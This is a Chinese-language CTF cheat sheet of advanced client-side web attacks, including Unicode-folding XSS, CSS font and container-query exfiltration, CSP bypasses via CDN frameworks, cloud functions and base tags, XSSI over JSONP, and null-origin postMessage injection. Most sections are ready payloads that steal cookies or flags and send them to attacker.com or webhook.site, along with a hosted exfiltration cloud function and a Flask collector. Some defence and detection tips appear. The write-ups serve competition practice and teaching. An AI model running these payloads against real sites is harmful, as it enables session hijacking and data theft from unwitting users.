# CTF Web - 高级客户端攻击

Unicode 绕过、纯 CSS 数据渗出、行为式 JS 框架、时间预言机、HMAC 绕过、CSP 绕过以及 XSSI 技术。

## 目录
- [Unicode 大小写折叠 XSS 绕过（UNbreakable 2026）](#unicode-case-folding-xss-bypass-unbreakable-2026)
- [CSS 字体字形宽度 + 容器查询渗出（UNbreakable 2026）](#css-font-glyph-width--container-query-exfiltration-unbreakable-2026)
- [Hyperscript CDN CSP 绕过（UNbreakable 2026）](#hyperscript-cdn-csp-bypass-unbreakable-2026)
- [通过 postMessage 的 PBKDF2 前缀时间预言机（UNbreakable 2026）](#pbkdf2-prefix-timing-oracle-via-postmessage-unbreakable-2026)
- [通过泄露的 JS 密钥实现客户端 HMAC 绕过（Codegate 2013）](#client-side-hmac-bypass-via-leaked-js-secret-codegate-2013)
- [终端控制字符混淆（SECCON 2015）](#terminal-control-character-obfuscation-seccon-2015)
- [通过云函数白名单域名的 CSP 绕过（BSidesSF 2025）](#csp-bypass-via-cloud-function-whitelisted-domain-bsidessf-2025)
- [通过 base 标签劫持的 CSP Nonce 绕过（BSidesSF 2026）](#csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026)
- [通过 JSONP 回调与云函数渗出的 XSSI（BSidesSF 2026）](#xssi-via-jsonp-callback-with-cloud-function-exfiltration-bsidessf-2026)
- [通过 link prefetch 的 CSP 绕过（Boston Key Party 2016）](#csp-bypass-via-link-prefetch-boston-key-party-2016)
- [通过共享父域 Cookie 注入的跨源 XSS（0CTF 2017）](#cross-origin-xss-via-shared-parent-domain-cookie-injection-0ctf-2017)
- [Chrome Unicode URL 规范化绕过（RCTF 2017）](#chrome-unicode-url-normalization-bypass-rctf-2017)
- [通过十进制 IP 与方括号记法绕过 XSS 点号过滤器（33C3 CTF 2016）](#xss-dot-filter-bypass-via-decimal-ip-and-bracket-notation-33c3-ctf-2016)
- [通过 Referer 头注入的 XSS（Tokyo Westerns 2017）](#xss-via-referer-header-injection-tokyo-westerns-2017)
- [用于认证绕过的 Java hashCode() 碰撞（CSAW 2017）](#java-hashcode-collision-for-auth-bypass-csaw-2017)
- [CSS @font-face unicode-range 数据渗出（Harekaze CTF 2018）](#css-font-face-unicode-range-data-exfiltration-harekaze-ctf-2018)
- [通过 data URI Iframe 的 postMessage 空源绕过（BackdoorCTF 2018）](#postmessage-null-origin-bypass-via-data-uri-iframe-backdoorctf-2018)
- [通过攻击者可控 MIME 类型加载同源脚本的 CSP 绕过（Midnight Sun CTF Finals 2018）](#csp-bypass-via-attacker-controlled-mime-type-for-same-origin-scripts-midnight-sun-ctf-finals-2018)
- [通过 __reactInternalInstance$ 提取 React 组件状态（RCTF 2018）](#react-component-state-extraction-via-__reactinternalinstance-rctf-2018)
- [通过 .js 用户名 + 存储型 self-XSS 的 CloudFlare 缓存投毒（CONFidence 2019 Teaser）](#cloudflare-cache-poisoning-via-js-username--stored-self-xss-confidence-2019-teaser)

---

## 现代浏览器信任边界补充（2025/2026）

### 弹窗消息与 opener 混淆

许多现代挑战赛前端允许子弹窗向父窗口发送 token 或 callback，却不校验来源。这通常是浏览器信任边界漏洞，而非后端密码学漏洞。

```javascript
window.addEventListener('message', function (event) {
  if (event.data && event.data.token) {
    setCookie(event.data.token);
  }
});
```

**防护：** 对照精确的允许列表校验 `event.origin`，要求 `event.source === popup`，并避免把原始 token 放到 URL fragment 中，除非它们是一次性 nonce。

### `Blob` / `data:` URL 内容混淆

有些应用在从用户可控来源读取生成内容后，会错误地信任 `blob:` 或 `data:` URL。当浏览器在 MIME 混淆之后把响应当作 HTML、脚本或图片执行时，这就变得危险。

**检查：**
- 校验 `Content-Type` 与 `X-Content-Type-Options`
- 检查页面和 iframe 中的 `URL.createObjectURL` / `data:` 流程
- 寻找攻击者可控的文件名或 MIME 嗅探路径，它们会把文本变成可执行内容

### OAuth 弹窗 + state 复用混淆

由于应用只保存部分 `state`，或使用弱重定向匹配函数，浏览器可能把控制权从一条 OAuth 流程交给另一条流程。如果 state 没有完全绑定到会话和 client ID，一条流程的 callback 就可能在另一条流程中被接受。

**检查清单：**
- 精确匹配 `client_id`
- 精确匹配 `redirect_uri`
- nonce/state 必须每次登录尝试唯一且只能使用一次

### 基于重定向的认证与登录投毒

登录后重定向到用户可控 URL 的页面可能携带某个值，该值稍后会被解释为用户名、账户 ID 或会话标识符。这是经典的“先重定向后信任”漏洞。

**寻找：**
- `?next=`、`?redirect=` 和 `?return=` 参数
- 保留 URL 中路径片段的登录 callback 流程
- 仅检查后缀的基于子域名的重定向校验

---

## Unicode 大小写折叠 XSS 绕过（UNbreakable 2026）

**模式（demolition）：** 服务端 sanitizer（Flask 正则 `<\s*/?\s*script`）只匹配 ASCII。第二层处理（Go `strings.EqualFold`）会应用 Unicode 大小写折叠，把 `ſ`（U+017F，拉丁长 s）规范化为 `s`。

**Payload：**
```html
<ſcript>location='https://webhook.site/ID?c='+document.cookie</ſcript>
```

**工作原理：**
1. Flask 正则检查 `<script` —— `<ſcript` 不匹配（在 ASCII 正则中 ſ ≠ s）
2. Go 的 `strings.EqualFold` 把 `ſ` 规范化为 `s`，将 `<ſcript>` 视为 `<script>`
3. 前端通过 `innerHTML` 插入 —— 浏览器解析这个如今合法的 script 标签

**用于绕过的其他 Unicode 折叠对：**
- `ſ`（U+017F）-> `s` / `S`
- `ı`（U+0131）-> `i` / `I`
- `ﬁ`（U+FB01）-> `fi`
- `K`（U+212A，开尔文符号）-> `k` / `K`

**关键洞察：** 不同层应用不同的规范化标准（仅 ASCII 的正则 vs. 感知 Unicode 的大小写折叠）会创造绕过机会。检查每一层分别执行了哪些处理。

---

## CSS 字体字形宽度 + 容器查询渗出（UNbreakable 2026）

**模式（larpin）：** 在不执行 JavaScript 的情况下，通过 CSS 注入渗出内联脚本内容（例如 `window.__USER_CONFIG__`）。利用自定义字形的 advance width 和 CSS 容器查询作为预言机。

**技术：**
1. **目标选择** —— CSS 选择器定位内联脚本：`script:not([src]):has(+script[src*='purify'])`
2. **自定义字体** —— 每个字符字形拥有唯一的 advance width：`width = (char_index + 1) * 1536` 字体单位
3. **容器查询预言机** —— 包裹元素使用 `container-type: inline-size`。容器查询匹配特定宽度范围以触发 background-image 请求：
```css
@container (min-width: 150px) and (max-width: 160px) {
  .probe { background: url('https://attacker.com/?char=a&pos=0'); }
}
```
4. **逐字符探测** —— 遍历位置，每次探测根据测得的宽度缩小到一个字符

**关键洞察：** CSS 容器查询（无需 JavaScript）结合自定义字体度量，为文本内容创造了像素级精确的预言机。即使面对阻止所有脚本的严格 CSP 也能生效。

---

## Hyperscript CDN CSP 绕过（UNbreakable 2026）

**模式（minegamble）：** CSP 允许 `cdnjs.cloudflare.com` 脚本。Hyperscript（`_hyperscript`）在 HTML sanitization 之后于客户端处理 `_=` 属性，从而实现 sanitization 之后的代码执行。

**Payload：**
```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/hyperscript/0.9.12/hyperscript.min.js"></script>
<div _="on load fetch '/api/ticket' then put document.cookie into its body"></div>
```

**工作原理：**
1. HTML 通过 sanitizer（没有内联脚本、没有事件处理器）
2. Hyperscript 库从 CDN 加载（CSP 允许）
3. Hyperscript 扫描 DOM 中的 `_=` 属性，并把它们作为行为指令执行
4. `on load` 触发任意操作，包括 fetch、DOM 操作、cookie 访问

**关键洞察：** Hyperscript、Alpine.js（`x-data`、`x-init`）、htmx（`hx-get`、`hx-trigger`）以及类似的声明式 JS 框架会执行来自 HTML 属性的代码，而 sanitizer 不认识这些属性。只要 CSP 允许任何一个托管于 CDN 的行为式框架，就能同时绕过 CSP 与 HTML sanitizer。

---

## 通过 postMessage 的 PBKDF2 前缀时间预言机（UNbreakable 2026）

**模式（svfgp）：** 服务端检查 `secret.startsWith(candidate)`，其中验证涉及昂贵的 PBKDF2（300 万次迭代）。不匹配时快速返回；匹配时运行完整 KDF，从而产生可测量的时间差异。

**通过 postMessage 渗出：**
1. 在弹窗中打开目标页面
2. 对每个字符位置，探测所有候选字符（`a-z0-9_}`）
3. 通过 `postMessage` / 响应计时测量往返时间
4. 延迟最高的字符 = 正确的前缀匹配

```javascript
async function probeChar(known, candidates) {
  const timings = {};
  for (const c of candidates) {
    const start = performance.now();
    // Navigate popup to verification endpoint with candidate prefix
    popup.location = `${TARGET}/verify?prefix=${known}${c}`;
    await waitForResponse();  // postMessage or load event
    timings[c] = performance.now() - start;
  }
  return Object.entries(timings).sort((a, b) => b[1] - a[1])[0][0];
}
```

**关键洞察：** 任何由短路前缀检查保护的昂贵服务端操作（PBKDF2、bcrypt、Argon2）都会创造时间预言机。`startsWith` 快速失败与完整 KDF 之间的时间差异，可通过弹窗导航计时跨源测量。

---

## 通过泄露的 JS 密钥实现客户端 HMAC 绕过（Codegate 2013）

**模式：** 应用在客户端构造带 HMAC 参数的请求 URL。密钥硬编码在经过混淆的 JavaScript 中。

**攻击步骤：**
1. 反混淆客户端 JS（jsbeautifier.org 或浏览器 DevTools 的 pretty-print）
2. 定位签名函数并提取硬编码的密钥
3. 直接在浏览器控制台中使用泄露的函数，为任意请求伪造有效签名

```javascript
// Discovered in deobfuscated main.js:
function buildUrl(page) {
    var sig = calcSHA1(page + "Ace in the Hole");  // Hardcoded secret
    return "/load?p=" + page + "&s=" + sig;
}

// Exploit: call the leaked global function in browser console
var forgedUrl = "/load?p=index.php&s=" + calcSHA1("index.php" + "Ace in the Hole");
// Fetching index.php via the p parameter returns raw PHP source code
```

**关键洞察：** 客户端 HMAC/签名方案从定义上就会泄露密钥 —— 签名密钥必须存在于 JavaScript 中。反混淆 JS，提取密钥，然后为任意参数值伪造签名。在浏览器控制台中检查像 `calcSHA1`、`hmac`、`sign` 这样的全局函数。

---

## 终端控制字符混淆（SECCON 2015）

服务端响应可能使用 ASCII 退格字符（0x08）隐藏数据。终端会把 `S\x08 ` 渲染为空格（覆盖 'S'），使 flag 在正常显示中不可见。通过读取原始字节来提取：

```python
import socket
s = socket.socket()
s.connect((host, port))
data = s.recv(4096)
flag = data.replace(b'\x08', b'').replace(b' ', b'')
# Or: filter only printable chars that aren't followed by backspace
```

---

## 通过云函数白名单域名的 CSP 绕过（BSidesSF 2025）

当 Content-Security-Policy 把云平台域名列入白名单时（例如 `*.us-central1.run.app`、`*.cloudfunctions.net`、`*.azurewebsites.net`）：

1. 向被白名单允许的云平台部署恶意脚本
2. 通过 `<script src="https://your-func-xxxxx.us-central1.run.app">` 加载 —— 可通过 CSP
3. 从存在漏洞的页面渗出数据

```python
# Google Cloud Function that serves exfiltration JS
def serveIt(request):
    js = """
    var xhr = new XMLHttpRequest();
    xhr.open('GET', location.origin + '/admin/secret', true);
    xhr.onload = function() {
        fetch('https://attacker.com/log?flag=' + encodeURIComponent(xhr.responseText));
    };
    xhr.send(null);
    """
    return (js, 200, {'Content-Type': 'application/javascript',
                       'Access-Control-Allow-Origin': '*'})
```

使用 `gcloud functions deploy serveIt --runtime python39 --trigger-http --allow-unauthenticated` 进行部署。

**关键洞察：** 云平台域名是共享基础设施。在 CSP 中把 `*.run.app` 或 `*.cloudfunctions.net` 加入白名单，会允许任何攻击者部署的函数提供脚本。对于云托管应用，优先使用 `nonce-based` 或 `hash-based` CSP，而不是域名白名单。

---

## 通过 base 标签劫持的 CSP Nonce 绕过（BSidesSF 2026）

**模式（web-tutorial-2）：** CSP 使用 `script-src 'nonce-xxx'` 将脚本执行限制为带 nonce 的脚本。然而，该 CSP 缺少 `base-uri` 指令。如果你能在某个从相对 URL 加载的带 nonce 脚本之前注入 HTML，就可以注入 `<base>` 标签，把该相对 URL 重定向到你的服务器。

**存在漏洞的 CSP：**
```text
Content-Security-Policy: script-src 'nonce-abc123'; default-src 'self'
```
注意：没有 `base-uri` 指令。

**存在漏洞的页面 HTML：**
```html
<!-- Attacker injects here via stored XSS, parameter injection, etc. -->
<base href="https://attacker.com/">
<!-- ... later in the page ... -->
<script nonce="abc123" src="test.js"></script>
```

**工作原理：**
1. `<base href="https://attacker.com/">` 标签改变页面上所有相对 URL 的基准 URL
2. 当浏览器遇到 `<script nonce="abc123" src="test.js">` 时，它会相对于新的基准解析 `test.js` -> `https://attacker.com/test.js`
3. 该脚本拥有合法的 nonce，因此 CSP 允许它
4. 脚本从攻击者的服务器加载，执行任意 JavaScript

**利用环境搭建：**
```python
# Host malicious test.js on attacker server
# test.js content:
"""
fetch('/api/flag')
  .then(r => r.text())
  .then(f => fetch('https://webhook.site/YOUR_ID?flag=' + encodeURIComponent(f)));
"""
```

**注入 payload：**
```html
<base href="https://attacker.com/">
```

**关键洞察：** `<base>` 标签会影响页面上所有相对 URL，包括带 nonce 的脚本。CSP `script-src 'nonce-xxx'` 只验证 nonce 是否匹配 —— 它并不限制脚本从何处加载（那需要带域名限制的 `script-src`）。只要 CSP 中没有 `base-uri 'self'` 或 `base-uri 'none'`，任何位于相对 URL 带 nonce 脚本之前的 HTML 注入点都可实现完整的 CSP 绕过。

**防御：** 在使用 nonce 的 CSP 策略中始终包含 `base-uri 'self'` 或 `base-uri 'none'`。这可以防止 `<base>` 标签注入重定向脚本来源。

**检测：** 检查 CSP 是否为 `script-src 'nonce-...'` 并且缺少 `base-uri` 指令。寻找出现在潜在注入点之后、带 nonce 的 `<script src="relative.js">` 标签（使用相对 URL 而非绝对 URL）。

**参考：** BSidesSF 2026 "web-tutorial-2"

---

## 通过 JSONP 回调与云函数渗出的 XSSI（BSidesSF 2026）

**模式（three-questions-3）：** 多阶段攻击链：
1. **Cookie 哈希反推：** 用户 ID cookie 为 `SHA1(numeric_id)`，其中 ID 是小整数（1-100000）。暴力破解哈希以恢复数字 ID。
2. **调试端点上的 IDOR：** `/debug/game-state?user_id=<numeric_id>` 返回游戏状态（通过 HTML 注释 + robots.txt 发现）。
3. **XSSI 渗出：** 管理员的游戏状态通过跨站脚本包含（Cross-Site Script Inclusion）被渗出。类似 JSONP 的端点（`/characters.js?callback=leak`）把响应数据包裹在函数调用中。通过管理员消息功能注入 `<script src>` 标签，以自定义 callback 加载该端点，从而把数据转发到攻击者可控的云函数。

```html
<!-- Injected via /admin-message endpoint -->
<script>
function leak(data) {
    // Exfiltrate to attacker's cloud function
    new Image().src = "https://attacker.cloudfunctions.net/exfil?d=" +
        encodeURIComponent(JSON.stringify(data));
}
</script>
<script src="/characters.js?callback=leak"></script>
```

```python
# Step 1: Brute-force SHA1 cookie to recover numeric user ID
import hashlib

cookie_hash = "a1b2c3d4..."  # From document.cookie
for i in range(1, 100001):
    if hashlib.sha1(str(i).encode()).hexdigest() == cookie_hash:
        print(f"User ID: {i}")
        break

# Step 2: Access debug endpoint
# GET /debug/game-state?user_id={recovered_id}
```

**关键洞察：** XSSI（跨站脚本包含，Cross-Site Script Inclusion）利用那些返回 JavaScript（JSONP 回调、JS 变量赋值）且包含敏感数据的端点。与 XSS 不同，XSSI 不需要向目标页面注入脚本 —— 它跨源加载目标的脚本。JSONP 端点中的 `callback` 参数是经典载体。结合会访问攻击者可控页面的管理员 bot，这使得服务端数据渗出成为可能。

**识别时机：** 应用存在 JSONP 端点，或提供带有动态数据的 JavaScript 文件。CSP 可能允许来自同源的 `script-src`。寻找 `?callback=` 或 `?jsonp=` 参数。攻击链通常组合：弱 cookie 哈希 -> IDOR -> XSSI -> 带外渗出。

**防御：** 禁用 JSONP/callback 参数。返回 `Content-Type: application/json`（而非 `application/javascript`）。添加 `X-Content-Type-Options: nosniff`。正确使用 CORS 而不是 JSONP。

---

## 通过 link prefetch 的 CSP 绕过（Boston Key Party 2016）

`<link rel="prefetch">` 不会被 CSP 的 `script-src` 指令阻止，从而实现无脚本的数据渗出：

```html
<link rel="prefetch" href="http://attacker.com/steal?data=SECRET">
<meta http-equiv="refresh" content="0; url=http://attacker.com/steal">
```

**关键洞察：** CSP 限制脚本执行，但不限制导航或资源预取。可使用 `<link rel="prefetch">` 或 `<meta http-equiv="refresh">` 进行无脚本渗出（当 XSS 可行但 `script-src` 阻止内联/远程 JS 时）。数据通过 URL 参数或 `Referer` 头发送。

---

## 通过共享父域 Cookie 注入的跨源 XSS（0CTF 2017）

**模式（complicated xss）：** 当攻击者可访问的页面与 XSS 目标共享同一个二级域名时（例如 `user.example.vip` 和 `admin.example.vip`），使用 `domain=.example.vip` 设置的 cookie 会发送到两个子域名。在攻击者可访问的页面上通过 cookie 值注入 XSS payload，然后把受害者重定向到管理界面，cookie 在那里渲染为 XSS。

```javascript
// On attacker-accessible subdomain: set cookie for shared parent domain
document.cookie = 'username=<script src=//example.invalid/payload.js></script>; path=/; domain=.example.invalid;';
// Redirect victim to admin interface on sibling subdomain
window.top.location = 'http://admin.example.invalid:8000';

// In payload.js: bypass sandbox by stealing XMLHttpRequest from iframe
var iframe = document.createElement('iframe');
iframe.src = 'about:blank';
document.body.appendChild(iframe);
window.XMLHttpRequest = iframe.contentWindow.XMLHttpRequest;
// Now use restored XMLHttpRequest to exfiltrate admin data
```

**关键洞察：** 域作用域的 cookie 会跨越子域名边界。如果任一子域名未经净化地反射 cookie 值，从另一个子域名设置恶意 cookie 就能在目标上实现 XSS。当沙箱环境覆盖了 `XMLHttpRequest` 时，iframe 技巧可以恢复它。

---

## Chrome Unicode URL 规范化绕过（RCTF 2017）

**模式：** Chrome 在 URL 处理过程中会把某些 Unicode 字符规范化为 ASCII 等价字符（IDNA/punycode 规范化）。这可以绕过应用施加在域名或 URL 组件上的长度限制或字符过滤。

**模糊测试 Unicode 到 ASCII 的映射：**
```python
# Fuzz Unicode chars that Chrome normalizes to specific ASCII
import unicodedata

target_char = 'a'  # Find Unicode chars that normalize to 'a'
results = []
for cp in range(0x100, 0xffff):
    c = chr(cp)
    # NFKC normalization (what browsers use for IDNA)
    normalized = unicodedata.normalize('NFKC', c)
    if normalized == target_char:
        results.append(f"U+{cp:04X} ({c}) -> {target_char}")

for r in results:
    print(r)
```

**已知有用的映射：**
```text
# Characters that normalize to ASCII equivalents:
U+FF41 (ａ) -> a    # Fullwidth Latin Small Letter A
U+FF42 (ｂ) -> b    # Fullwidth Latin Small Letter B
...
U+FF5A (ｚ) -> z    # Fullwidth Latin Small Letter Z
U+2100 (℀) -> a/c   # Account Of
U+2101 (℁) -> a/s   # Addressed to the Subject
U+FF0F (／) -> /    # Fullwidth Solidus
U+FF1A (：) -> :    # Fullwidth Colon
```

**利用场景：**
```python
# Application enforces max 6-character domain
# Unicode domain uses 6 chars but normalizes to 8+ ASCII chars
unicode_domain = "\uff41\uff42\uff43\uff44\uff45\uff46"  # 6 fullwidth chars
# Chrome normalizes to: "abcdef" (6 ASCII chars)
# But some checks see: 6 Unicode code points

# Bypass character filter on domain
# Application blocks 'x' in domain names
# Use fullwidth 'ｘ' (U+FF58) instead
url = "http://e\uff58ample.com/payload"
# Chrome normalizes to http://example.com/payload
```

**关键洞察：** Chrome 的 IDNA/punycode 规范化会把某些 Unicode 字符转换为 ASCII 等价字符。6 个字符的 Unicode 域名可能解析为 8 个字符的 ASCII 域名，从而绕过应用施加的长度检查。全角拉丁字符（U+FF00-U+FF5E）特别有用，因为它们与 ASCII 一一对应。这适用于任何未采用与浏览器相同规范化的客户端 URL 校验。

---

## 通过十进制 IP 与方括号记法绕过 XSS 点号过滤器（33C3 CTF 2016）

**模式（yoso）：** 当 XSS 过滤器从 URL 中剥离点号（阻止 `attacker.com` 和 `document.cookie`）时，可通过以下方式绕过：(1) 把 IP 地址转换为十进制格式（`92.123.45.67` → 单个整数），从而消除 URL 中的所有点号。(2) 使用 JavaScript 方括号记法进行属性访问：`window["location"]`、`document["cookie"]`。(3) 使用 `"str"["concat"]()` 而不是 `+` 运算符进行字符串拼接。

```html
<!-- Filter blocks dots, breaking: document.cookie, attacker.com -->
<!-- Bypass: decimal IP + bracket notation -->
<script>
  window["location"] = "http://1551576387/"["concat"](document["cookie"])
</script>

<!-- Decimal IP conversion: -->
<!-- 92*256^3 + 123*256^2 + 45*256 + 67 = 1551576387 -->
<!-- http://1551576387/ resolves to 92.123.45.67 -->
```

**关键洞察：** 十进制 IP 地址在 URL 中合法且不含点号。结合 JavaScript 的方括号记法（使用字符串键而非点号访问），可以绕过任何针对点号字符的过滤器。

---

## 通过 Referer 头注入的 XSS（Tokyo Westerns 2017）

**模式：** HTTP `Referer` 头未经净化就被反射到 `<meta http-equiv="refresh">` 标签（或其他 HTML 上下文）中，从而启用 XSS。结合 WebRTC ICE 候选泄漏，可以发现服务器的内部 IP，用于后续对仅限 localhost 访问的端点发起 SSRF。

```html
<!-- Vulnerable page template — Referer header reflected verbatim: -->
<meta http-equiv="refresh" content="0; url=REFERER_VALUE">

<!-- Inject XSS by sending a crafted Referer: -->
<!-- Referer: javascript:alert(document.cookie) -->
<!-- Produces: <meta http-equiv="refresh" content="0; url=javascript:alert(document.cookie)"> -->
```

```python
import requests

TARGET = "http://target/page"

# Step 1: XSS via Referer in meta refresh context
xss_payload = "javascript:fetch('https://attacker.com/?c='+document.cookie)"
r = requests.get(TARGET, headers={"Referer": xss_payload})
# If target reflects Referer into meta refresh, victim browser executes the JS
```

**与 WebRTC 内部 IP 泄漏结合：**
```javascript
// WebRTC ICE candidates leak internal IPs without user interaction
// Inject this payload to discover internal network topology
var pc = new RTCPeerConnection({
    iceServers: [{urls: "stun:stun.l.google.com:19302"}]
});
pc.createDataChannel("");
pc.createOffer().then(o => pc.setLocalDescription(o));
pc.onicecandidate = function(ice) {
    if (!ice || !ice.candidate || !ice.candidate.candidate) return;
    // Candidate string contains internal IP: "192.168.x.x" or "10.x.x.x"
    fetch('https://attacker.com/?ip=' + encodeURIComponent(ice.candidate.candidate));
};
```

```bash
# Full attack chain:
# 1. Find page that reflects Referer without sanitization
curl -v -H "Referer: test_marker" http://target/page 2>&1 | grep "test_marker"

# 2. Inject XSS payload that runs WebRTC to leak internal IP
# 3. Use leaked internal IP for SSRF to localhost:80 or internal services
# e.g., http://192.168.1.1/admin — accessible only from internal network
```

**关键洞察：** `Referer` 头很少被净化，因为它通常不被视为传统意义上的“用户输入”。当它被反射到 `<meta refresh>`、`<script>` 或 URL 属性中时，就能启用 XSS。WebRTC `RTCPeerConnection` 的 ICE 候选可在没有任何用户交互或特殊权限的情况下泄漏内部 IP —— 这在初始 XSS 之后对测绘内部网络非常有用。

---

## 用于认证绕过的 Java hashCode() 碰撞（CSAW 2017）

**模式：** Java 的 `String.hashCode()` 使用基于 31 的多项式滚动哈希，并伴随 32 位整数溢出。较小的键空间和简单的结构使得寻找碰撞非常容易。当应用使用 `hashCode()` 进行密码比较或 token 校验时，可以伪造一个碰撞字符串。

```java
// Java hashCode formula:
// h = 0
// for each char c: h = 31 * h + c  (with 32-bit overflow)

// Vulnerable authentication:
if (password.hashCode() == storedHash) {
    grantAccess();   // WRONG: hashCode collisions trivially found
}
```

```python
def java_hashcode(s):
    """Replicate Java's String.hashCode() in Python."""
    h = 0
    for c in s:
        h = (31 * h + ord(c)) & 0xFFFFFFFF
    # Handle Java's signed 32-bit integer behavior
    if h >= 0x80000000:
        h -= 0x100000000
    return h

# Verify: known collision pair
target = "Pas$ion"
assert java_hashcode("ParDJon") == java_hashcode(target)
print(f"hashCode('ParDJon') = {java_hashcode('ParDJon')}")
print(f"hashCode('Pas$ion') = {java_hashcode(target)}")
# Both return the same value

# Find collisions for an arbitrary target string:
target_hash = java_hashcode("secretPassword")

# Brute-force short strings:
import itertools, string
charset = string.printable.strip()
for length in range(4, 9):
    for candidate in itertools.product(charset, repeat=length):
        s = ''.join(candidate)
        if java_hashcode(s) == target_hash:
            print(f"Collision found: '{s}'")
            break
```

**已知碰撞对：**
```text
"Aa"   == "BB"        (hashCode = 2112)
"AaBB" == "BBAa"      (longer collision)
"ParDJon" == "Pas$ion"
```

**系统性碰撞生成：**
```python
# For any two characters a, b where ord(a)*31 + ord(b) == ord(c)*31 + ord(d):
# The strings ending in "ab" and "cd" will have the same hash contribution
# Exploit: find char pairs with equal (31*h + ord(c)) mod 2^32

# Quick collision finder for 2-char suffix:
def find_collision(target_str):
    target_h = java_hashcode(target_str)
    for c1 in range(32, 127):
        for c2 in range(32, 127):
            candidate = target_str[:-1] + chr(c1) + chr(c2)
            # ... adjust prefix to match hash
    pass
```

**关键洞察：** Java 的 `hashCode()` 由于其简单的多项式结构和 32 位溢出，会产生平凡的碰撞。绝不要将其用于安全敏感的比较（密码、token、签名）。碰撞空间很稠密 —— 对大多数哈希值而言，都存在许多短的碰撞字符串。`hashCode()` 只应用于哈希表桶分配，绝不要用于相等性/认证检查。

**检测：** 使用 `password.hashCode() == storedHash` 的 Java 源代码、通过 `token.hashCode()` 比较 token，或任何使用 `.hashCode()` 而非 `equals()` 并结合安全哈希（bcrypt、PBKDF2 等）的安全检查。

---

## CSS @font-face unicode-range 数据渗出（Harekaze CTF 2018）

**模式：** 为每个字符定义一个自定义 `@font-face`，其 `unicode-range` 恰好匹配一个码点。当无头浏览器（或管理员 bot）渲染包含目标文本的元素时，浏览器会为实际出现的每个字符分别请求不同的字体 URL。攻击者服务器的日志会揭示目标元素中存在哪些字符。

```css
/* Each @font-face triggers a fetch only if that character exists in .target */
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=a'); unicode-range: U+0061; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=b'); unicode-range: U+0062; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=c'); unicode-range: U+0063; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=0'); unicode-range: U+0030; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=1'); unicode-range: U+0031; }
/* ... one per character in the target alphabet ... */
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=_'); unicode-range: U+005F; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=%7B'); unicode-range: U+007B; } /* { */
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=%7D'); unicode-range: U+007D; } /* } */

/* Apply the font to the element containing the secret */
.target { font-family: exfil; }
```

```python
# Generate the full @font-face CSS payload
import string

charset = string.ascii_lowercase + string.digits + "_{}"
css_rules = []
for c in charset:
    code_point = f"U+{ord(c):04X}"
    encoded_c = c if c.isalnum() else f"%{ord(c):02X}"
    css_rules.append(
        f"@font-face {{ font-family: exfil; "
        f"src: url('http://attacker.com/leak?c={encoded_c}'); "
        f"unicode-range: {code_point}; }}"
    )
css_rules.append(".target { font-family: exfil; }")
payload = "\n".join(css_rules)

# Host as CSS file — MUST serve with Content-Type: text/css for cross-origin
# Inject via: <link rel="stylesheet" href="http://attacker.com/exfil.css">
# Or via CSS injection: <style>@import url('http://attacker.com/exfil.css');</style>
```

```python
# Server-side: collect leaked characters
from flask import Flask, request

app = Flask(__name__)
leaked_chars = set()

@app.route('/leak')
def leak():
    c = request.args.get('c', '')
    leaked_chars.add(c)
    print(f"Leaked chars so far: {''.join(sorted(leaked_chars))}")
    # Return a minimal valid font file (or 404 — the request itself is the leak)
    return '', 204

app.run(host='0.0.0.0', port=80)
```

**局限与变通方法：**
```text
# unicode-range leaks character SET, not order or count
# Leaked: {a, c, f, g, l, _} from "flag_cfg" — no positional info

# To recover ordering, combine with CSS positional tricks:
# 1. Use ::first-letter with a unique font to leak position 1
# 2. Use text-indent + overflow: hidden tricks to isolate characters
# 3. Chain with :nth-child selectors if target chars are in separate elements
```

**关键洞察：** CSS `@font-face` 配合 `unicode-range` 仅对目标元素中实际出现的字符触发字体请求。在阻止脚本但允许 `style-src` 的严格 CSP 下也能生效。跨源 CSS 必须包含 `Content-Type: text/css`。它泄漏的是字符集合（而非顺序），所以如果顺序很重要，需结合基于位置的 CSS 技巧。另见 [CSS 字体字形宽度 + 容器查询渗出](#css-font-glyph-width--container-query-exfiltration-unbreakable-2026) 技术，以获得更精确的纯 CSS 预言机。

---

### 通过 data URI Iframe 的 postMessage 空源绕过（BackdoorCTF 2018）

**模式：** 当 Web 应用校验 `postMessage` 来源时，`data:` URI iframe 拥有 `null` 源，可以绕过同源检查。许多 postMessage 处理器检查 `event.origin !== expected`，却没有考虑 `null` 源，从而允许从沙箱上下文注入。

**存在漏洞的处理器模式：**
```javascript
// Target application's message handler:
window.addEventListener('message', function(event) {
    // Weak origin check — doesn't handle null origin
    if (event.origin === 'http://trusted.com' || !event.origin) {
        // Process message — renders user-controlled HTML/JS
        document.getElementById('content').innerHTML = event.data.details.sender_username;
    }
});
```

**通过 data: URI iframe 利用：**
```html
<iframe src="data:text/html,<script>
var w = window.open('http://target/page');
setTimeout(function(){
    w.postMessage({type:'audio', details:{
        sender_username:'<img src=x onerror=fetch(`http://attacker/`+document.cookie)>'}
    }, '*');
}, 1000);
</script>"></iframe>
```

**替代方案：沙箱 iframe 方法：**
```html
<!-- sandbox attribute without allow-same-origin also produces null origin -->
<iframe sandbox="allow-scripts" srcdoc="
<script>
    parent.postMessage({type:'audio', details:{
        sender_username:'<img src=x onerror=fetch(`http://attacker/`+document.cookie)>'}
    }, '*');
</script>
"></iframe>
```

```python
# Host the exploit page on attacker server
exploit_html = '''
<html><body>
<iframe src="data:text/html,
<script>
var w = window.open('http://target/messages');
setTimeout(function(){
    w.postMessage({
        type: 'audio',
        details: {
            sender_username: '<img src=x onerror=fetch(`http://attacker.com/steal?c=`+document.cookie)>'
        }
    }, '*');
}, 1500);
</script>
"></iframe>
</body></html>
'''
# Serve this page, then send the URL to the admin bot
```

**关键洞察：** `data:` URI iframe 拥有 `null` 源。许多 postMessage 处理器检查 `event.origin !== expected`，却没有考虑 null 源，从而允许从沙箱上下文注入。`sandbox` 属性不带 `allow-same-origin` 时也会产生 `null` 源。务必以 `null` 源测试 postMessage 处理器，方法是使用 `data:` URI 或沙箱 iframe。修复方法是显式拒绝 `null` 和空源：`if (!event.origin || event.origin === 'null') return;`。

---

